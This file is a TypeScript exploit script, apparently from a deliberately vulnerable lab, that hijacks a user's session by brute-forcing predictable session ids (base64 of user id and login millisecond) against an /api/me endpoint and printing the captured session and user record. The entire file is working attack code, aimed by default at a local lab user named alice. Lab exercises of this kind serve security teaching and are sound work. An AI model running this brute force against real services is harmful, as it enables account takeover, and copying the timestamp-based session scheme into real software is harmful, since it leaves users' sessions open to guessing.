// Session hijack via predictable id. Demonstrates VULN #3.
// Strategy: session id = base64(`${userId}.${Date.now()}`). Knowing the
// approximate login time + userId, brute force the millisecond.
import { PrismaClient } from "@prisma/client";

const BASE = process.env.BASE_URL ?? "http://localhost:3000";
const argUserId = process.argv[2];
const windowMs = parseInt(process.argv[3] ?? "60000", 10);

async function resolveUserId(): Promise<number> {
  if (argUserId) return parseInt(argUserId, 10);
  // Default: look alice up so re-seeded ids don't break the lab.
  const prisma = new PrismaClient();
  try {
    const u = await prisma.user.findUnique({ where: { username: "alice" } });
    if (!u) throw new Error("alice not found in DB — run `npm run seed` first.");
    return u.id;
  } finally {
    await prisma.$disconnect();
  }
}

async function main() {
  const userId = await resolveUserId();
  console.log(`[hijack] userId=${userId} window=${windowMs}ms (back from now)`);
  const now = Date.now();
  let tried = 0;

  for (let t = now; t > now - windowMs; t--) {
    tried++;
    const candidate = Buffer.from(`${userId}.${t}`).toString("base64");
    const r = await fetch(`${BASE}/api/me`, {
      headers: { cookie: `sid=${candidate}` },
    });
    if (r.ok) {
      const me = await r.json();
      console.log(`\n  HIT after ${tried} tries`);
      console.log(`     sid=${candidate}`);
      console.log(`     user=${JSON.stringify(me)}`);
      process.exit(0);
    }
    if (tried % 1000 === 0) process.stdout.write(".");
  }
  console.log(`\nno hit in window. try larger window or different userId.`);
  process.exit(1);
}

main();
